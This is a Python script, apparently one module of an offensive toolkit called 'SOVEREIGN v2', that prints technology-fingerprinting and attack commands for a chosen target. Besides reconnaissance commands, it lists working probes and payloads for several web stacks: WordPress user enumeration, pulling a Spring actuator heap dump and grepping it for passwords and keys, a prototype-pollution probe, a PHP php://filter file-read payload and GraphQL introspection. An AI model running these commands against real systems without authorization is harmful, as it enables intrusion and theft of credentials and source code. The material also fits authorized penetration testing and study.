"""SOVEREIGN v2 — Technology Fingerprinting"""

def S(t): print(f"\n\033[96m{'═'*58}\n  {t}\n{'═'*58}\033[0m")
def s(t): print(f"\n\033[94m  ▸ {t}\033[0m")
def C(c,d=""):
    if d: print(f"\033[90m    # {d}\033[0m")
    print(f"\033[93m    $ {c}\033[0m")
def I(t): print(f"\033[90m    {t}\033[0m")

def run(target, url, out):
    S("TECHNOLOGY FINGERPRINTING — Stack-Specific Attack Surface")
    I("Identify stack → hunt stack-specific vulns → higher hit rate")

    s("Full Stack Detection")
    cmds = [
        (f"whatweb -a 3 {url} -v 2>/dev/null | tee {out}/whatweb.txt", "Comprehensive tech detection"),
        (f"curl -sI {url} | tee {out}/headers.txt", "Response headers"),
        (f"curl -sI {url} | grep -iE 'server|x-powered|x-aspnet|x-generator|via|x-drupal|x-wp'", "Framework hints"),
        (f"nuclei -u {url} -t technologies/ -o {out}/technologies.txt -silent 2>/dev/null", "Nuclei tech templates"),
        (f"wafw00f {url} 2>/dev/null", "WAF detection"),
        (f"curl -s {url}/robots.txt", "robots.txt — reveals path structure"),
        (f"dig {target} ANY +noall +answer 2>/dev/null", "All DNS records"),
        (f"curl -sk 'https://api.shodan.io/dns/resolve?hostnames={target}&key=YOUR_KEY'", "Shodan info"),
    ]
    for cmd, desc in cmds:
        C(cmd, desc)

    s("Stack-Specific Vulnerability Focus")
    stacks = {
        "WordPress": [
            f"wpscan --url {url} --enumerate u,vp,vt --api-token YOUR_TOKEN",
            f"nuclei -u {url} -t cves/ -tags wordpress -severity high,critical",
        ],
        "Drupal": [
            f"droopescan scan drupal -u {url}",
            f"nuclei -u {url} -tags drupal -severity high,critical",
        ],
        "Spring/Java": [
            f"nuclei -u {url} -tags spring,java,log4j -severity critical",
            f"# Test Spring actuators: /actuator, /actuator/env, /actuator/heapdump",
            f"curl -s {url}/actuator/env | jq .",
            f"curl -s {url}/actuator/heapdump -o {out}/heapdump.bin && strings {out}/heapdump.bin | grep -iE 'password|secret|key'",
        ],
        "Node.js/Express": [
            f"# Test prototype pollution",
            f"curl -s '{url}?__proto__[polluted]=true' | grep polluted",
            f"nuclei -u {url} -tags node,express,javascript",
        ],
        "PHP": [
            f"# Test common PHP vulns",
            f"curl -s '{url}/?page=php://filter/convert.base64-encode/resource=index.php' | base64 -d | head -20",
            f"nuclei -u {url} -tags php -severity high,critical",
        ],
        "GraphQL": [
            f"# Introspection",
            f"curl -s -X POST {url}/graphql -H 'Content-Type: application/json' -d '{{\"query\":\"{{__schema{{types{{name}}}}}}}}\"'",
        ],
    }
    for stack, stack_cmds in stacks.items():
        C(f"# === {stack} specific ===")
        for cmd in stack_cmds:
            C(cmd) if not cmd.startswith("#") else I(cmd.lstrip("# "))

    print(f"\n\033[92m[✓] Fingerprinting complete\033[0m")
